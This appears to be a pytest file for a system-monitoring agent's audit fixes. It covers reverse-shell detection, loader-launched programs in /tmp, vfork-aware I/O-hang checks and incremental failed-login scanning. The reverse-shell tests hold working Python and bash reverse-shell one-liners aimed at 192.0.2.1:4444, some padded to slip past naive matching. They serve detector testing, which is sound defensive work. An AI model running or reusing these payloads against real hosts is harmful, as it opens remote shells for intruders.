"""Low findings of the audit of 2026-12-27: hidden reverse shells, vfork() as an I/O hang, the cost of the login scan."""
import random
import re
import time
from types import SimpleNamespace

import pytest

import root_helper
from checks import kernel, security_auth
from checks.security_auth import AuthChecks
from checks.security_suspicious import SuspiciousChecks, _loaded_program, is_revshell, runs_remote_shell

SH, PY = "/usr/bin/bash", "/usr/bin/python3.12"
PY_SHELL = "import socket,os\ns=socket.socket()\ns.connect(('192.0.2.1',4444))\nos.dup2(s.fileno(),0)\nos.system('sh')"


# ── reverse shells ──────────────────────────────────────────────────────────
@pytest.mark.parametrize("exe,argv", [
    (PY, ["python3", "-c", PY_SHELL]),
    (PY, ["x", "-uc", "#" + "x" * 5000 + "\n" + PY_SHELL]),
    (PY, ["python3", "-c" + PY_SHELL]),
    ("", ["python3", "-c", PY_SHELL]),
    (PY, ["python3", "-Xtracemalloc", "-c", PY_SHELL]),
    (SH, ["bash", "-norc", "-c", ": " + "x" * 5000 + "\nbash -i >& /dev/tcp/192.0.2.1/4444 0>&1"]),
    (SH, ["bash", "-c", ": " + "x" * 5000 + "\nbash -i >& /dev/tcp/192.0.2.1/4444 0>&1"]),
    (SH, ["bash", "-lc", ": " + "x" * 5000 + "; sh -i 2>&1 > /dev/tcp/192.0.2.1/4444 0<&2"]),
])
def test_line_breaks_and_padding_do_not_hide_a_reverse_shell(exe, argv):
    assert not is_revshell(" ".join(argv)) and runs_remote_shell(exe, argv)


@pytest.mark.parametrize("exe,argv", [
    (PY, ["python3", "-c", "import socket\nimport subprocess\ns=socket.create_connection(('192.0.2.1',80))\nsubprocess.run(['ls'])"]),
    (PY, ["python3", "/opt/app/main.py", "socket connect dup2("]),
    (SH, ["bash", "-c", "x" * 5000 + "\nuntil echo > /dev/tcp/192.0.2.1/5432; do sleep 1; done"]),
    (SH, ["bash", "-c", "x" * 5000 + "\nexec 3<>/dev/tcp/192.0.2.1/80; cat <&3"]),
    (SH, ["bash", "-c", "until ssh -i /root/.ssh/k h1 'echo > /dev/tcp/db/5432'; do sleep 5; done"]),
    ("/usr/bin/node", ["node", "-c", PY_SHELL]),                    # a text about it, not code that runs
    (SH, ["bash", "-c"]), (PY, ["python3", "-c"]), ("", []), (SH, ["bash", "-l"]),
])
def test_ordinary_code_is_no_reverse_shell(exe, argv):
    assert not runs_remote_shell(exe, argv)


@pytest.mark.parametrize("exe,argv,program", [
    ("/usr/lib/x86_64-linux-gnu/ld-linux-x86-64.so.2", ["ld.so", "/tmp/tool", "60"], "/tmp/tool"),
    ("/usr/lib64/ld-2.28.so", ["ld.so", "--library-path", "/opt/lib", "/opt/../tmp/tool"], "/tmp/tool"),
    ("/usr/lib/ld-linux-aarch64.so.1", ["ld.so", "--list", "/tmp/app"], ""),
    ("/usr/lib64/ld-linux-x86-64.so.2", ["ld.so", "--verify", "/tmp/build/a.out"], ""),
    ("/usr/lib/ld-linux-x86-64.so.2", ["ld.so", "--preload"], ""),
    (SH, ["bash", "/tmp/tool.sh"], ""),
])
def test_the_program_given_to_the_dynamic_loader(exe, argv, program):
    assert _loaded_program(exe, argv) == program


@pytest.mark.parametrize("ignore,found", [([], 1), (["/tmp/tool"], 0)])
def test_a_program_in_tmp_started_by_the_loader_is_found(monkeypatch, ignore, found):
    from checks import procfs, security_suspicious
    monkeypatch.setattr(procfs, "pids", lambda: ["4999999"])
    monkeypatch.setattr(procfs, "read", lambda pid, name: {"comm": "tool\n", "cmdline": "ld.so\0/tmp/tool\0"}[name])
    monkeypatch.setattr(security_suspicious.os, "readlink", lambda p: "/usr/lib64/ld-linux-x86-64.so.2")
    scan = SuspiciousChecks()
    scan.config = {"checks": {"security": {"suspicious_ignore": ignore}}}
    assert scan._scan_suspicious_processes() == ["'tool' (PID 4999999) executing from temp dir: /tmp/tool"][:found]


# ── I/O hang ────────────────────────────────────────────────────────────────
def _hang(monkeypatch, stuck, places, answer=None):
    """The finding when `stuck` wait in two rounds; places: ps lines "pid ppid wchan"."""
    def run(argv, **kw):
        lines = ["D %s %s" % s for s in stuck.items()] if argv[-1] == "state,pid,comm" else places
        return SimpleNamespace(stdout="\n".join(lines))
    monkeypatch.setattr(kernel.subprocess, "run", run)
    monkeypatch.setattr(kernel, "privileged", lambda op, args: answer)
    obj = kernel.KernelChecks()
    obj.config = {"checks": {"kernel": {"monitor_io_hangs": True}}}
    obj.should_report = lambda key, msg: True
    obj.check_uninterruptible_processes()
    return obj.check_uninterruptible_processes()[0]


@pytest.mark.parametrize("place", ["kernel_clone", "do_fork", "_do_fork", "wait_for_vfork_done"])
def test_parents_waiting_in_vfork_are_no_hang(monkeypatch, place):
    e = _hang(monkeypatch, {"10": "nfsd", "11": "nfsd"}, ["PID PPID WCHAN", "10 1 " + place, "11 1 " + place])
    assert e["status"] == "OK"


def test_the_root_helper_is_asked_where_they_wait(monkeypatch):
    e = _hang(monkeypatch, {"10": "a", "11": "b"}, ["10 1 -", "11 1 -"],
              {"rc": 0, "out": "10 1 kernel_clone\n11 1 kernel_clone\n"})
    assert e["status"] == "OK" and root_helper.command_allowed(["ps", "-eo", "pid,ppid,wchan:32"])


def test_what_cannot_be_told_is_still_a_hang(monkeypatch):
    assert _hang(monkeypatch, {"10": "a", "11": "b"}, ["10 1 -", "11 1 -"])["status"] == "CRITICAL"
    assert _hang(monkeypatch, {"10": "a", "11": "b"}, [], {"rc": 124, "out": ""})["status"] == "CRITICAL"


def test_a_vfork_parent_does_not_add_to_one_waiting_process(monkeypatch):
    places = ["10 1 kernel_clone", "11 1 rpc_wait_bit_killable"]
    assert _hang(monkeypatch, {"10": "a", "11": "b"}, places)["status"] == "OK"


def test_a_child_stuck_on_a_dead_mount_counts_with_its_parents(monkeypatch):
    places = ["10 1 kernel_clone", "11 10 kernel_clone", "12 11 rpc_wait_bit_killable", "13 1 kernel_clone"]
    e = _hang(monkeypatch, {"10": "make", "11": "sh", "12": "cc", "13": "nfsd"}, places)
    assert e["status"] == "CRITICAL" and e["message"].endswith(": make (PID: 10), sh (PID: 11), cc (PID: 12)")


# ── failed logins: only new lines are read ──────────────────────────────────
class Journal:
    """journalctl over a list of (time, text); the cursor is the number of an entry."""

    def __init__(self):
        self.entries, self.now, self.asked, self.read, self.fail = [], 1800000000, [], 0, False

    def add(self, text, at=None):
        self.entries.append((self.now if at is None else at, text))

    def stream(self, args, status):
        self.asked.append(args)
        status.update(any=False, ok=False)
        after = [int(a.partition("=")[2]) for a in args if a.startswith("--after-cursor=")]
        if self.fail and after:
            return
        minutes = [int(b.split()[0]) for a, b in zip(args, args[1:]) if a == "--since"]
        chosen = [i for i, (at, _t) in enumerate(self.entries)
                  if (not after or i > after[0]) and (not minutes or at >= self.now - minutes[0] * 60)]
        for i in chosen[-1:] if "-n" in args else chosen:
            status["any"] = True
            self.read += 1
            stamp = time.strftime("%Y-%m-%dT%H:%M:%S+0000", time.gmtime(self.entries[i][0]))
            yield "%s host %s" % (stamp, self.entries[i][1])
        if chosen and "--show-cursor" in args:
            yield "-- cursor: %d" % chosen[-1]
        status["ok"] = True


@pytest.fixture
def journal(monkeypatch):
    j = Journal()
    monkeypatch.setattr(AuthChecks, "_journal_stream", staticmethod(j.stream))
    monkeypatch.setattr(security_auth.time, "time", lambda: j.now)
    monkeypatch.setattr(security_auth, "AUTH_LOG_FILES", [])
    return j


def _failed(pid, last=5, user="root"):
    return "sshd[%d]: Failed password for %s from 192.0.2.%d port 22 ssh2" % (pid, user, last)


def test_only_new_lines_are_read(journal):
    check = AuthChecks()
    for i in range(50):
        journal.add(_failed(i))
    assert check._auth_scan({})[1] == {"192.0.2.5": 50} and journal.read == 50
    journal.now += 60
    journal.add(_failed(99))
    assert check._auth_scan({})[1] == {"192.0.2.5": 51} and journal.read == 51
    assert check._auth_scan({})[0] == 51 and journal.read == 51               # nothing new


def test_the_result_is_that_of_reading_the_whole_window(journal, monkeypatch):
    monkeypatch.setattr(security_auth, "SLICE", 1)                           # to the second, like journalctl
    rnd, check = random.Random(7), AuthChecks()
    for _ in range(400):
        for _ in range(rnd.randrange(12)):
            journal.now += rnd.randrange(9)
            pid = rnd.randrange(60)
            journal.add("sshd[%d]: Accepted password for u from 192.0.2.1 port 22 ssh2" % pid if rnd.random() < .1
                        else _failed(pid, rnd.randrange(9), "u%d" % rnd.randrange(5)))
        journal.now += rnd.choice((5, 30, 400))
        got = check._auth_scan({"window_minutes": 20})
        whole = AuthChecks()._scan((l for l in journal.stream(["--since", "20 minutes ago"], {})), {})
        assert got == whole


def test_a_login_in_a_later_cycle_takes_its_failures_back(journal):
    check = AuthChecks()
    journal.add(_failed(1))
    journal.add(_failed(2))
    assert check._auth_scan({})[0] == 2
    journal.now += 60
    journal.add("sshd[1]: Accepted publickey for root from 192.0.2.5 port 22 ssh2")
    journal.add(_failed(1))
    assert check._auth_scan({}) == (1, {"192.0.2.5": 1}, {"root": 1}, {})


def test_failures_leave_with_the_window_and_a_restart_keeps_the_burst(journal):
    check = AuthChecks()
    for i in range(30):
        journal.add(_failed(i))
    check._auth_scan({})
    journal.now += 1800
    journal.add(_failed(100, 6))
    assert check._auth_scan({})[0] == 31
    assert AuthChecks()._auth_scan({}) == check._auth_scan({})                # a new agent sees the same
    journal.now += 1801 + security_auth.SLICE
    assert check._auth_scan({})[1] == {"192.0.2.6": 1}
    journal.now += 7200
    assert check._auth_scan({})[0] == 0
    assert not check._auth_recent.slices and not check._auth_recent.open and check._auth_recent.kept == [0, 0, 0]


def test_a_cursor_that_cannot_be_used_means_reading_the_window_again(journal):
    check = AuthChecks()
    for i in range(30):
        journal.add(_failed(i))
    assert check._auth_scan({})[0] == 30
    journal.fail = True
    journal.add(_failed(31))
    assert check._auth_scan({})[0] == 31                                      # neither lost nor counted twice
    assert [a for a in journal.asked[-1] if a.startswith("--")] == ["--since", "--show-cursor"]


def test_a_read_cut_short_is_not_counted_twice(journal, monkeypatch):
    check = AuthChecks()
    journal.add(_failed(1))
    check._auth_scan({})

    def cut(args, status):                                                    # stopped by the time limit: no cursor line
        for line in journal.stream(args, status):
            if not line.startswith("--"):
                yield line
    journal.add(_failed(2))
    monkeypatch.setattr(AuthChecks, "_journal_stream", staticmethod(cut))
    assert check._auth_scan({})[0] == 2
    assert check._auth_scan({})[0] == 2


def test_other_settings_and_a_clock_set_back_start_again(journal):
    check = AuthChecks()
    journal.add(_failed(1))
    check._auth_scan({})
    assert check._auth_scan({"ignore_ips": ["192.0.2.5"]})[0] == 0
    assert check._auth_scan({})[0] == 1
    journal.now -= 600
    assert check._auth_scan({})[0] == 1
    assert "--since" in journal.asked[-1]


def test_what_is_kept_is_bounded_and_the_count_is_not_lost(journal, monkeypatch):
    monkeypatch.setattr(security_auth, "MAX_KEPT", 100)
    monkeypatch.setattr(security_auth, "MAX_PENDING", 50)
    check = AuthChecks()
    for i in range(1000):
        journal.now += 1
        journal.add(_failed(i, i % 5, "name%d" % i))
    count, addresses, accounts, _ = check._auth_scan({})
    kept = check._auth_recent
    assert count == 1000 and len(kept.open) <= 50
    assert max(kept.kept) <= 100 and len(accounts) <= 100 and "name999" in accounts and len(addresses) == 5
    assert kept.kept == [sum(len(s[i]) for s in kept.slices.values()) for i in (1, 2, 3)]


def test_the_message_does_not_change_when_nothing_happens(journal, agent):
    agent.config = {"checks": {"security": {"auth_failures": {"enabled": True, "threshold": 20}}}}
    agent._reverse_name = lambda a: ""
    for i in range(30):
        journal.add(_failed(i))
    e = agent.check_auth_failures()[0]
    assert e["status"] == "WARNING" and re.match(r"Repeated failed logins in the last 60m \(10-50 attempts\), most from 192\.0\.2\.5\.", e["message"])
    for _ in range(5):
        journal.now += 60
        assert agent.check_auth_failures() == []
